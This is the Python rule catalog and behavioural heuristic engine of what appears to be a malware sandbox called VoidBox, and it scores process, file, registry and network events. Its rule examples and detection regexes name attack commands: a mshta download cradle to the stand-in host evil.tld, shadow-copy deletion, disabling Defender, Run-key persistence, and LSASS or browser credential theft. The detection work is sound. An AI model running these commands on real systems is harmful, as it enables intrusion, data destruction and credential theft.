"""Heuristic rule catalog and behavioral verdict escalation engine for VoidBox."""

from __future__ import annotations

import ipaddress
import re
import threading
from collections import deque
from pathlib import Path
from typing import Optional

from voidbox.core.allowlist import BaselineAllowlist, load_baseline_allowlist
from voidbox.core.custom_rules import CompiledCustomRule, load_custom_rules
from voidbox.core.event_bus import EventBus, utc_now_iso
from voidbox.core.models import (
    EventCategory,
    HeuristicHit,
    HeuristicRule,
    Severity,
    TargetMetadata,
    TelemetryEvent,
    VerdictStatus,
    VerdictTransition,
)

RULES_CATALOG: list[HeuristicRule] = [
    # --- GOOD (Informational / Baseline) ---
    HeuristicRule(
        rule_id="GOOD_CLEAN_EXEC",
        title="Clean Execution Baseline",
        verdict_tier=VerdictStatus.GOOD,
        score_delta=0,
        description="Target started under armed telemetry hooks with no malicious static indicators.",
        example="Signed utility launched with normal arguments and zero obfuscation.",
    ),
    HeuristicRule(
        rule_id="GOOD_NO_SHELL_SPAWN",
        title="No Unexpected Shell Spawn",
        verdict_tier=VerdictStatus.GOOD,
        score_delta=0,
        description="Target executed without spawning cmd, PowerShell, mshta, or script host children.",
        example="Standalone application running only its primary process.",
    ),
    HeuristicRule(
        rule_id="GOOD_LOCAL_IO_ONLY",
        title="Localized File and Process I/O",
        verdict_tier=VerdictStatus.GOOD,
        score_delta=0,
        description="Observed I/O stayed within expected working directories without executable drops.",
        example="Application writing only local log or output files in its working folder.",
    ),
    HeuristicRule(
        rule_id="GOOD_NO_PERSISTENCE",
        title="No Persistence Tampering",
        verdict_tier=VerdictStatus.GOOD,
        score_delta=0,
        description="No Run/RunOnce, Startup folder, Scheduled Task, or Policy keys were modified.",
        example="Clean run leaving HKCU\\...\\Run and Startup folders untouched.",
    ),
    HeuristicRule(
        rule_id="GOOD_SIGNED_UNPACKED_PE",
        title="Signed Unpacked PE Binary",
        verdict_tier=VerdictStatus.GOOD,
        score_delta=0,
        description="PE binary includes an Authenticode Security directory and normal section entropy (<= 7.2).",
        example="Digitally signed installer or system tool with .text entropy ~6.2.",
    ),
    HeuristicRule(
        rule_id="GOOD_CLEAN_EXIT",
        title="Clean Target Exit",
        verdict_tier=VerdictStatus.GOOD,
        score_delta=0,
        description="Target process exited with code 0 without triggering suspicious or dangerous rules.",
        example="Benign console tool exiting cleanly with status 0.",
    ),
    # --- SUSPICIOUS (Score 10-25) ---
    HeuristicRule(
        rule_id="SUSP_SHELL_SPAWN",
        title="Command Shell or Script Host Spawn",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=20,
        description="Target spawned a command shell or living-off-the-land script interpreter child process.",
        example="sample.exe spawning cmd.exe, powershell.exe, wscript.exe, or mshta.exe.",
        mitre_id="T1059",
        mitre_tactic="Execution",
    ),
    HeuristicRule(
        rule_id="SUSP_TEMP_EXEC_DROP",
        title="Executable or Script Dropped in Staging Directory",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=20,
        description="Executable, DLL, or script written to or launched from Temp, AppData, Public, or ProgramData.",
        example="Payload creating %TEMP%\\stage2.exe or %APPDATA%\\updater.vbs.",
        mitre_id="T1105",
        mitre_tactic="Command and Control",
    ),
    HeuristicRule(
        rule_id="SUSP_RECON_COMMAND",
        title="Host or Network Reconnaissance Command",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=15,
        description="Discovery commands executed to enumerate user, domain, network, or running processes.",
        example="whoami /all, ipconfig /all, systeminfo, net user, nltest, or tasklist.",
        mitre_id="T1082",
        mitre_tactic="Discovery",
    ),
    HeuristicRule(
        rule_id="SUSP_RAW_IP_CONN",
        title="Direct Connection to Raw IP Address",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=20,
        description="Outbound socket connected directly to an external IPv4/IPv6 address without DNS lookup.",
        example="Target connecting directly to 185.220.101.4:8080 without prior DNS query.",
        mitre_id="T1071",
        mitre_tactic="Command and Control",
    ),
    HeuristicRule(
        rule_id="SUSP_PACKED_HIGH_ENTROPY",
        title="High-Entropy Packed or Encrypted PE Section",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=15,
        description="PE section Shannon entropy exceeds 7.2, indicating packing, encryption, or compressed payload.",
        example="UPX or custom crypter binary with .rsrc or .data entropy 7.85.",
        mitre_id="T1027.002",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="SUSP_EVASION_SLEEP_OR_VM",
        title="Anti-Analysis, Sandbox, or Sleep Evasion",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=20,
        description="Behavior or artifacts consistent with debugger checks, VM/Sandbox detection, or sleep stalling.",
        example="Checking IsDebuggerPresent, WDAGUtilityAccount, VMware/VBox strings, or long sleep delays.",
        mitre_id="T1497",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="SUSP_MEM_WEBHOOK_OR_CRED",
        title="Webhook or Credential Exfiltration Indicator",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=25,
        description="Process memory, DNS, or network telemetry contains webhook URLs or credential keywords.",
        example="Discord/Telegram webhook URL or browser password extraction strings in memory.",
        mitre_id="T1567",
        mitre_tactic="Exfiltration",
    ),
    HeuristicRule(
        rule_id="SUSP_ENCODED_STRINGS",
        title="Obfuscated or Base64-Encoded Command Strings",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=15,
        description="Command line or memory shows caret escaping, backticks, or Base64-encoded payloads.",
        example="p^o^w^e^r^s^h^e^l^l or [Convert]::FromBase64String(...) in command arguments.",
        mitre_id="T1027",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="SUSP_NONSTANDARD_PORT",
        title="Outbound Connection on Non-Standard Port",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=15,
        description="Outbound network connection targeting a non-standard port outside 53/80/123/443.",
        example="TCP connection to remote port 4444, 1337, 8081, or 9001.",
        mitre_id="T1571",
        mitre_tactic="Command and Control",
    ),
    HeuristicRule(
        rule_id="SUSP_SUSPICIOUS_REGISTRY_READ_WRITE",
        title="Sensitive Registry Key Modification",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=15,
        description="Modification or anomalous access to sensitive system, environment, or startup registry paths.",
        example="Writing values under HKCU\\Environment or Security Center subkeys.",
        mitre_id="T1112",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="SUSP_UNSIGNED_SUSPICIOUS_APIS",
        title="Unsigned PE with Suspicious Win32 API Strings",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=15,
        description="Unsigned PE contains multiple memory-injection, network-download, or anti-debug API names.",
        example="Unsigned binary referencing VirtualAllocEx, WriteProcessMemory, and URLDownloadToFile.",
        mitre_id="T1106",
        mitre_tactic="Execution",
    ),
    # --- DANGEROUS (Score 35-80) ---
    HeuristicRule(
        rule_id="DANG_ENCODED_HIDDEN_PS",
        title="Hidden and Encoded PowerShell Execution",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=50,
        description="PowerShell launched with encoded commands combined with hidden window or policy bypass flags.",
        example="powershell.exe -NoP -W Hidden -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA...",
        mitre_id="T1059.001",
        mitre_tactic="Execution",
    ),
    HeuristicRule(
        rule_id="DANG_LOLBIN_DOWNLOAD_EXEC",
        title="LOLBin Download-and-Execute Cradle",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=60,
        description="Living-off-the-land binary retrieving and executing a remote payload over HTTP/HTTPS.",
        example="mshta http://evil.tld/p.hta or powershell iwr ... | iex or certutil -urlcache -f ...",
        mitre_id="T1218",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="DANG_AUTORUN_PERSISTENCE",
        title="Autorun Persistence Mechanism Established",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=45,
        description="Persistence installed via Run/RunOnce, Startup folder, Scheduled Task, IFEO, or Service key.",
        example="reg add HKCU\\...\\CurrentVersion\\Run /v Updater /d C:\\Users\\Public\\bot.exe",
        mitre_id="T1547.001",
        mitre_tactic="Persistence",
    ),
    HeuristicRule(
        rule_id="DANG_DEFENSE_DISABLE",
        title="Security Defense or Recovery Sabotage",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=65,
        description="Attempt to disable Windows Defender, Firewall, AMSI, Event Logs, or delete Shadow Copies.",
        example="vssadmin delete shadows /all /quiet or Set-MpPreference -DisableRealtimeMonitoring $true.",
        mitre_id="T1562.001",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="DANG_TAMPER_POLICY_TOOL",
        title="System Policy Tool Lockout Tampering",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=70,
        description="Target attempted to disable Task Manager, Registry Editor, or CMD via System Policies.",
        example="Setting DisableTaskMgr=1, DisableRegistryTools=1, or DisableCMD=1.",
        mitre_id="T1562.001",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="DANG_TAMPER_KILLER_CMD",
        title="Security / Analysis Tool Process Killer",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=75,
        description="Command attempting to terminate Task Manager, VoidBox, or security monitoring processes.",
        example="taskkill /f /im taskmgr.exe or Stop-Process -Name VoidBox.",
        mitre_id="T1562.001",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="DANG_TAMPER_VOIDBOX_FILES",
        title="VoidBox Self-Protection Violation",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=80,
        description="Target attempted to delete, modify, or tamper with VoidBox binaries, state, or telemetry logs.",
        example="Attempted deletion or overwrite of VoidBox_Reports\\report.json or telemetry logs.",
        mitre_id="T1562.001",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="DANG_RANSOMWARE_BURST",
        title="Ransomware-Like File Modification Burst",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=75,
        description="Rapid burst of file writes, renames, or deletions across user directories.",
        example="12+ distinct files created, renamed, or encrypted within a 4-second window.",
        mitre_id="T1486",
        mitre_tactic="Impact",
    ),
    HeuristicRule(
        rule_id="DANG_CREDENTIAL_LSASS_BROWSER",
        title="LSASS or Browser Credential Harvesting",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=65,
        description="Attempt to dump LSASS/SAM credentials or read browser Login Data / Local State secrets.",
        example="Accessing Chrome Login Data / Local State or running MiniDump on lsass.exe.",
        mitre_id="T1003.001",
        mitre_tactic="Credential Access",
    ),
    HeuristicRule(
        rule_id="DANG_WINR_STAGE_CHAIN",
        title="Staged Win+R Obfuscated Payload Chain",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=55,
        description="Win+R command chains obfuscation with LOLBin execution and remote URL/IP retrieval.",
        example="cmd /c p^o^w^e^r^s^h^e^l^l -enc ... downloading payload from remote URL.",
        mitre_id="T1204.002",
        mitre_tactic="Execution",
    ),
    HeuristicRule(
        rule_id="DANG_PROCESS_INJECTION_CHAIN",
        title="Process Injection or Hollowing Chain",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=60,
        description="Strong indicators of cross-process memory allocation, write, and remote thread execution.",
        example="VirtualAllocEx + WriteProcessMemory + CreateRemoteThread or NtUnmapViewOfSection.",
        mitre_id="T1055",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="SUSP_YARA_MATCH",
        title="YARA Rule Match (Suspicious Indicator)",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=25,
        description="A YARA signature matched a dropped file or process memory buffer.",
        example="YARA rule matching suspicious scripting or staging indicators.",
        mitre_id="T1027",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="DANG_YARA_MATCH",
        title="YARA Malware Signature Match",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=65,
        description="A high/critical severity YARA rule matched a dropped file, target binary, or memory buffer.",
        example="YARA match on VoidBox_Infostealer_Browser_Targets or VoidBox_Process_Injection_APIs.",
        mitre_id="T1027",
        mitre_tactic="Defense Evasion",
    ),
    HeuristicRule(
        rule_id="DANG_CLIPBOARD_CRYPTO_HIJACK",
        title="Clipboard Crypto-Address Hijack (ClipBanker)",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=70,
        description="A cryptocurrency wallet address in the Windows clipboard was silently replaced with a different address.",
        example="BTC/ETH/TRX address swapped in clipboard by a clipper process.",
        mitre_id="T1115",
        mitre_tactic="Collection",
    ),
    HeuristicRule(
        rule_id="SUSP_CLIPBOARD_CLICKFIX_CMD",
        title="Suspicious Command Written to Clipboard (ClickFix)",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=30,
        description="An encoded PowerShell cradle or remote LOLBin command was written to the Windows clipboard.",
        example="Clipboard populated with mshta https://... or powershell -enc ...",
        mitre_id="T1115",
        mitre_tactic="Collection",
    ),
    HeuristicRule(
        rule_id="SUSP_ZIP_BOMB",
        title="Potential Zip Bomb / Archive Flood Detected",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=40,
        description="Archive central directory declares extreme compression ratio, >2 GB unpacked size, or nested zip-bomb layout.",
        example="42.zip or archive with >100:1 compression ratio.",
        mitre_id="T1499",
        mitre_tactic="Impact",
    ),
    HeuristicRule(
        rule_id="DANG_SCHTASKS_PERSISTENCE",
        title="Scheduled Task XML Persistence Created",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=60,
        description="A new or modified Windows Task Scheduler XML job was created in System32\\Tasks during execution.",
        example="Malware registers a hidden logon/interval scheduled task pointing to a dropped payload.",
        mitre_id="T1053.005",
        mitre_tactic="Persistence",
    ),
    HeuristicRule(
        rule_id="DANG_WMI_PERSISTENCE",
        title="WMI Permanent Event Subscription Persistence",
        verdict_tier=VerdictStatus.DANGEROUS,
        score_delta=65,
        description="A permanent WMI Event Consumer subscription (Event ID 5861) was registered for fileless persistence.",
        example="CommandLineEventConsumer / ActiveScriptEventConsumer registered via WMI.",
        mitre_id="T1546.003",
        mitre_tactic="Persistence",
    ),
    HeuristicRule(
        rule_id="SUSP_FAKE_NET_C2_BEACON",
        title="Outbound HTTP/C2 Request Intercepted by FakeNet",
        verdict_tier=VerdictStatus.SUSPICIOUS,
        score_delta=35,
        description="Target attempted outbound HTTP/HTTPS communication intercepted by VoidBox's local FakeNet decoy.",
        example="POST /gate.php or GET /beacon answered with decoy 200 OK by FakeNetSimulator.",
        mitre_id="T1071.001",
        mitre_tactic="Command and Control",
    ),
]

_RULES_BY_ID: dict[str, HeuristicRule] = {rule.rule_id: rule for rule in RULES_CATALOG}

_SHELL_CHILDREN = frozenset(
    {
        "cmd.exe",
        "powershell.exe",
        "pwsh.exe",
        "wscript.exe",
        "cscript.exe",
        "mshta.exe",
        "rundll32.exe",
        "regsvr32.exe",
        "certutil.exe",
        "bitsadmin.exe",
        "schtasks.exe",
        "wmic.exe",
    }
)

_STAGING_DIR_FRAGMENTS = (
    "\\temp\\",
    "\\appdata\\local\\temp\\",
    "\\appdata\\roaming\\",
    "\\users\\public\\",
    "\\programdata\\",
)

_EXEC_SCRIPT_EXTS = (
    ".exe",
    ".dll",
    ".scr",
    ".com",
    ".bat",
    ".cmd",
    ".ps1",
    ".vbs",
    ".vbe",
    ".js",
    ".jse",
    ".wsf",
    ".hta",
    ".msi",
    ".py",
)

_STANDARD_NET_PORTS = frozenset({53, 80, 123, 443})
_LOOPBACK_OR_UNSPEC = frozenset({"", "127.0.0.1", "::1", "0.0.0.0", "::", "localhost", "255.255.255.255"})

_BENIGN_BROWSER_NAMES = frozenset(
    {
        "msedge.exe",
        "msedgewebview2.exe",
        "chrome.exe",
        "firefox.exe",
        "brave.exe",
        "opera.exe",
        "vivaldi.exe",
        "iexplore.exe",
        "identity_helper.exe",
        "browser_broker.exe",
        "microsoftedgeupdate.exe",
    }
)

_BENIGN_SYSTEM_DIR_FRAGMENTS = (
    "\\program files\\",
    "\\program files (x86)\\",
    "\\windows\\",
)

_BENIGN_BROWSER_PATH_FRAGMENTS = (
    "\\microsoft\\edge\\",
    "\\google\\chrome\\",
    "\\mozilla firefox\\",
    "\\bravesoftware\\",
    "\\opera\\",
    "\\vivaldi\\",
)

_NON_CONN_NET_ACTIONS = frozenset(
    {
        "NET_LOCKDOWN",
        "NET_PREBLOCK_EXE",
        "NET_AUTO_BLOCK_CHILD",
        "NET_IP_BLOCKED",
        "NET_IP_UNBLOCKED",
        "NET_RULES_CLEARED",
    }
)


def is_benign_browser_process(proc_name: str, exe_path: str = "") -> bool:
    """Return True if process is a known system-installed browser or browser helper."""
    name_l = (proc_name or "").strip().lower()
    path_l = (exe_path or "").strip().lower()
    if path_l:
        if any(frag in path_l for frag in _STAGING_DIR_FRAGMENTS):
            return False
        if name_l in _BENIGN_BROWSER_NAMES and any(
            frag in path_l for frag in _BENIGN_SYSTEM_DIR_FRAGMENTS
        ):
            return True
        if name_l == "setup.exe" and any(frag in path_l for frag in _BENIGN_BROWSER_PATH_FRAGMENTS):
            return True
        return False
    return name_l in _BENIGN_BROWSER_NAMES


def _is_valid_ip_literal(value: str) -> bool:
    if not value:
        return False
    try:
        ipaddress.ip_address(value.strip("[]"))
        return True
    except ValueError:
        return False

_WEBHOOK_DOMAINS = (
    "discord.com/api/webhooks",
    "discordapp.com/api/webhooks",
    "api.telegram.org",
    "hooks.slack.com",
    "webhook.site",
    "pastebin.com",
    "ngrok",
    "trycloudflare.com",
    "duckdns.org",
)

_RECON_RE = re.compile(
    r"\b(?:whoami|ipconfig|systeminfo|tasklist|quser|qwinsta|nltest|net\s+user|net\s+localgroup|net\s+group|arp\s+-a|route\s+print)\b",
    re.IGNORECASE,
)

_HIDDEN_PS_FLAGS_RE = re.compile(
    r"(?:^|\s)-(?:w|win|window|windowstyle)\s+(?:hidden|1|min|minimized)\b",
    re.IGNORECASE,
)
_BYPASS_PS_RE = re.compile(
    r"(?:^|\s)-(?:ep|exec|executionpolicy)\s+bypass\b",
    re.IGNORECASE,
)
_PS_ENC_FLAG_RE = re.compile(
    r"(?:^|\s)[-/]e(?:c|n(?:c(?:o(?:d(?:e(?:d(?:c(?:o(?:m(?:m(?:a(?:n(?:d)?)?)?)?)?)?)?)?)?)?)?)?)?\s+[A-Za-z0-9+/='\"\s]{8,}",
    re.IGNORECASE,
)

_DEFENSE_DISABLE_RE = re.compile(
    r"(?:vssadmin\s+delete\s+shadows|wbadmin\s+delete\s+(?:catalog|systemstatebackup)|"
    r"bcdedit\s+/set\s+.*recoveryenabled\s+no|set-mppreference\s+.*disablerealtimemonitoring|"
    r"disablebehaviormonitoring|disableioavprotection|netsh\s+advfirewall\s+set\s+.*state\s+off|"
    r"sc\s+(?:stop|config|delete)\s+windefend|amsiinitfailed|amsiutils|wevtutil\s+cl\b)",
    re.IGNORECASE,
)

_POLICY_TAMPER_RE = re.compile(
    r"(?:disabletaskmgr|disableregistrytools|disablecmd|policies\\system|policies\\explorer)",
    re.IGNORECASE,
)

_KILLER_CMD_RE = re.compile(
    r"(?:taskkill|tskill|stop-process|wmic\s+process\s+.*delete)\b.*?"
    r"(?:taskmgr|regedit|voidbox|procexp|procmon|processhacker|msmpeng|windefend|defender|cmd\.exe)",
    re.IGNORECASE,
)

_AUTORUN_CMD_RE = re.compile(
    r"(?:schtasks\s+/create|new-scheduledtask|register-scheduledtask|"
    r"currentversion\\run(?:once)?\b|sc\s+create\b|\\start menu\\programs\\startup\\)",
    re.IGNORECASE,
)

_CRED_CMD_RE = re.compile(
    r"(?:lsass|sekurlsa|comsvcs\.dll.*minidump|procdump.*lsass|reg\s+save\s+hklm\\(?:sam|security|system)|"
    r"\\login data\b|\\local state\b|logins\.json|key4\.db)",
    re.IGNORECASE,
)

_LOLBIN_DL_RE = re.compile(
    r"(?:mshta\s+https?://|certutil\s+.*-urlcache|bitsadmin\s+.*/transfer|"
    r"(?:regsvr32|rundll32)\b.*https?://|"
    r"(?:curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|urldownloadtofile)\b.*https?://)",
    re.IGNORECASE,
)


class HeuristicEngine:
    """Thread-safe behavioral heuristic engine maintaining verdict, score, hits, and transitions."""

    def __init__(self, event_bus: EventBus, custom_rule_dirs: Optional[list[Path]] = None) -> None:
        self._event_bus = event_bus
        self._custom_rule_dirs = custom_rule_dirs
        self._lock = threading.RLock()
        self._status: VerdictStatus = VerdictStatus.IDLE
        self._score: int = 0
        self._reason: str = "Awaiting target execution"
        self._hits: dict[str, HeuristicHit] = {}
        self._transitions: list[VerdictTransition] = []
        self._recent_file_ops: deque[tuple[float, str]] = deque()
        self._benign_browser_pids: set[int] = set()
        self._suspicious_pids: set[int] = set()
        self._known_target_ips: set[str] = set()
        self._custom_rules: list[CompiledCustomRule] = []
        self._rules_by_id: dict[str, HeuristicRule] = {}
        self._allowlist: BaselineAllowlist = load_baseline_allowlist()
        self._reload_custom_rules_locked()

    def _reload_custom_rules_locked(self) -> None:
        self._rules_by_id = dict(_RULES_BY_ID)
        self._custom_rules = load_custom_rules(self._custom_rule_dirs)
        for cr in self._custom_rules:
            if cr.rule.rule_id not in self._rules_by_id:
                self._rules_by_id[cr.rule.rule_id] = cr.rule

    def reload_rules_and_allowlist(self) -> int:
        """Reload external community rules and allowlist.json live."""
        with self._lock:
            self._allowlist = load_baseline_allowlist()
            self._reload_custom_rules_locked()
            return len(self._custom_rules)

    def reset(self) -> None:
        with self._lock:
            self._status = VerdictStatus.IDLE
            self._score = 0
            self._reason = "Awaiting target execution"
            self._hits.clear()
            self._transitions.clear()
            self._recent_file_ops.clear()
            self._benign_browser_pids.clear()
            self._suspicious_pids.clear()
            self._known_target_ips.clear()
            self._reload_custom_rules_locked()

    def _is_benign_browser_event_locked(self, event: TelemetryEvent, details: dict) -> bool:
        pid = event.pid
        if pid is not None and pid in self._benign_browser_pids:
            return True
        if pid is not None and pid in self._suspicious_pids:
            return False
        proc_name = (event.process_name or str(details.get("name", ""))).strip()
        exe_path = str(details.get("exe_path") or details.get("path") or "").strip()
        if proc_name and is_benign_browser_process(proc_name, exe_path):
            return True
        return False

    def get_rules_catalog(self) -> list[HeuristicRule]:
        with self._lock:
            return list(RULES_CATALOG) + [cr.rule for cr in self._custom_rules]

    def get_status(self) -> VerdictStatus:
        with self._lock:
            return self._status

    def get_score(self) -> int:
        with self._lock:
            return self._score

    def get_reason(self) -> str:
        with self._lock:
            return self._reason

    def get_hits(self) -> list[HeuristicHit]:
        with self._lock:
            return list(self._hits.values())

    def get_transitions(self) -> list[VerdictTransition]:
        with self._lock:
            return list(self._transitions)

    def set_initial_running_good(
        self,
        elapsed_ms: float = 0.0,
        reason: str = "Target started under armed hooks with no suspicious activity",
    ) -> None:
        to_emit: list[dict] = []
        with self._lock:
            if self._status != VerdictStatus.IDLE:
                return
            if self._score == 0:
                self._record_rule_locked(
                    "GOOD_CLEAN_EXEC",
                    evidence=reason,
                    elapsed_ms=elapsed_ms,
                    pid=None,
                    allow_transition=False,
                    emit_queue=to_emit,
                )
            target_status = self._tier_for_score(self._score)
            self._apply_transition_locked(
                to_status=target_status,
                reason=reason,
                rule_id="GOOD_CLEAN_EXEC" if target_status == VerdictStatus.GOOD else "",
                elapsed_ms=elapsed_ms,
                emit_queue=to_emit,
            )
        self._flush_emits(to_emit)

    def mark_killed(self, reason: str, elapsed_ms: Optional[float] = None) -> None:
        to_emit: list[dict] = []
        with self._lock:
            eff_ms = round(self._event_bus.elapsed_ms(), 2) if elapsed_ms is None else elapsed_ms
            if self._status != VerdictStatus.KILLED:
                prev = self._status
                self._status = VerdictStatus.KILLED
                self._reason = reason
                tr = VerdictTransition(
                    elapsed_ms=eff_ms,
                    timestamp_iso=utc_now_iso(),
                    from_status=prev,
                    to_status=VerdictStatus.KILLED,
                    score=self._score,
                    reason=reason,
                    rule_id="KILL_SWITCH",
                )
                self._transitions.append(tr)
                to_emit.append(
                    {
                        "category": EventCategory.VERDICT,
                        "severity": Severity.CRITICAL,
                        "action": "VERDICT_KILLED",
                        "target": VerdictStatus.KILLED.value,
                        "summary": f"[KILLED] {prev.value} -> KILLED (score {self._score}): {reason}",
                        "details": {
                            "from_status": prev.value,
                            "to_status": VerdictStatus.KILLED.value,
                            "score": self._score,
                            "reason": reason,
                        },
                        "elapsed_ms": eff_ms,
                    }
                )
            else:
                self._reason = reason
        self._flush_emits(to_emit)

    def evaluate_metadata(self, meta: TargetMetadata) -> None:
        to_emit: list[dict] = []
        with self._lock:
            self._target_name_lower = (meta.display_name or "").strip().lower()
            self._target_path_lower = (meta.path or "").strip().lower()
            self._target_is_signed_unpacked = False
            if meta.pe_info and meta.pe_info.get("is_pe"):
                pe = meta.pe_info
                is_signed_unpacked = bool(pe.get("has_authenticode_sig")) and not bool(pe.get("packed_warning"))
                self._target_is_signed_unpacked = is_signed_unpacked
                if pe.get("packed_warning"):
                    self._record_rule_locked(
                        "SUSP_PACKED_HIGH_ENTROPY",
                        evidence=f"Max PE section entropy {pe.get('max_entropy', 0.0):.2f} > 7.2",
                        elapsed_ms=0.0,
                        pid=None,
                        emit_queue=to_emit,
                    )
                susp_apis = pe.get("suspicious_apis", [])
                if not pe.get("has_authenticode_sig") and len(susp_apis) >= 3:
                    self._record_rule_locked(
                        "SUSP_UNSIGNED_SUSPICIOUS_APIS",
                        evidence=f"Unsigned PE with APIs: {', '.join(susp_apis[:6])}",
                        elapsed_ms=0.0,
                        pid=None,
                        emit_queue=to_emit,
                    )
                anti_vm = [str(x) for x in pe.get("anti_vm_indicators", [])]
                explicit_vm = {
                    "wdagutilityaccount",
                    "sbiedll",
                    "vboxhook",
                    "vboxservice",
                    "vboxtray",
                    "vmwareservice",
                    "vmwaretray",
                    "vmtoolsd",
                    "red hat virtio",
                    "cuckoomon",
                }
                has_explicit_vm = any(m.lower() in explicit_vm for m in anti_vm)
                if has_explicit_vm or (not is_signed_unpacked and len(anti_vm) >= 2):
                    self._record_rule_locked(
                        "SUSP_EVASION_SLEEP_OR_VM",
                        evidence=f"Static Anti-VM/Sandbox indicators in PE: {', '.join(anti_vm[:6])} (may evade Sandbox)",
                        elapsed_ms=0.0,
                        pid=None,
                        emit_queue=to_emit,
                    )
                if is_signed_unpacked:
                    self._record_rule_locked(
                        "GOOD_SIGNED_UNPACKED_PE",
                        evidence=f"Signed {pe.get('machine', 'PE')} binary (max entropy {pe.get('max_entropy', 0.0):.2f})",
                        elapsed_ms=0.0,
                        pid=None,
                        allow_transition=False,
                        emit_queue=to_emit,
                    )

            if meta.winr_deobfuscated:
                deobf = meta.winr_deobfuscated
                norm = str(deobf.get("normalized", ""))
                decoded = " ".join(str(x) for x in deobf.get("decoded_b64", []))
                combined = f"{norm} {decoded}".strip()
                lolbins = [str(x).lower() for x in deobf.get("lolbins", [])]
                urls = list(deobf.get("urls", []))
                ips = list(deobf.get("ips", []))
                is_obf = bool(deobf.get("is_obfuscated"))

                if is_obf or decoded:
                    self._record_rule_locked(
                        "SUSP_ENCODED_STRINGS",
                        evidence=f"Win+R flags: {', '.join(deobf.get('flags', [])[:3]) or 'obfuscated payload'}",
                        elapsed_ms=0.0,
                        pid=None,
                        emit_queue=to_emit,
                    )

                if (
                    ("powershell" in lolbins or "pwsh" in lolbins)
                    and (_PS_ENC_FLAG_RE.search(norm) or bool(decoded))
                    and (_HIDDEN_PS_FLAGS_RE.search(norm) or _BYPASS_PS_RE.search(norm))
                ):
                    self._record_rule_locked(
                        "DANG_ENCODED_HIDDEN_PS",
                        evidence=norm[:180],
                        elapsed_ms=0.0,
                        pid=None,
                        emit_queue=to_emit,
                    )

                if lolbins and (urls or ips) and (
                    is_obf
                    or len(lolbins) >= 2
                    or any(lb in lolbins for lb in ("mshta", "certutil", "bitsadmin", "rundll32", "regsvr32"))
                ):
                    self._record_rule_locked(
                        "DANG_WINR_STAGE_CHAIN",
                        evidence=f"LOLBins={lolbins} IOCs={(urls + ips)[:3]}",
                        elapsed_ms=0.0,
                        pid=None,
                        emit_queue=to_emit,
                    )

                self._inspect_command_text_locked(combined, pid=None, elapsed_ms=0.0, emit_queue=to_emit)
            elif meta.command_line:
                self._inspect_command_text_locked(meta.command_line, pid=None, elapsed_ms=0.0, emit_queue=to_emit)

        self._flush_emits(to_emit)

    def evaluate_event(self, event: TelemetryEvent) -> None:
        if event.category in (EventCategory.HEURISTIC, EventCategory.VERDICT, EventCategory.DIFF):
            return

        to_emit: list[dict] = []
        with self._lock:
            cat = event.category
            action_up = (event.action or "").upper()
            elapsed_ms = event.elapsed_ms
            pid = event.pid
            details = event.details or {}

            if cat == EventCategory.PROCESS:
                self._eval_process_locked(event, action_up, details, pid, elapsed_ms, to_emit)
            elif cat == EventCategory.NETWORK:
                self._eval_network_locked(event, details, pid, elapsed_ms, to_emit)
            elif cat == EventCategory.DNS:
                self._eval_dns_locked(event, details, pid, elapsed_ms, to_emit)
            elif cat == EventCategory.FILE:
                self._eval_file_locked(event, action_up, details, pid, elapsed_ms, to_emit)
            elif cat == EventCategory.REGISTRY:
                self._eval_registry_locked(event, action_up, details, pid, elapsed_ms, to_emit)
            elif cat == EventCategory.MEMORY:
                if not self._is_benign_browser_event_locked(event, details):
                    self._eval_memory_locked(event, details, pid, elapsed_ms, to_emit)
            elif cat == EventCategory.EVASION:
                if action_up == "CLIPBOARD_CRYPTO_SWAP":
                    self._record_rule_locked(
                        "DANG_CLIPBOARD_CRYPTO_HIJACK",
                        evidence=event.summary or event.target or action_up,
                        elapsed_ms=elapsed_ms,
                        pid=pid,
                        emit_queue=to_emit,
                    )
                elif action_up == "CLIPBOARD_SUSPICIOUS_CMD":
                    self._record_rule_locked(
                        "SUSP_CLIPBOARD_CLICKFIX_CMD",
                        evidence=event.summary or event.target or action_up,
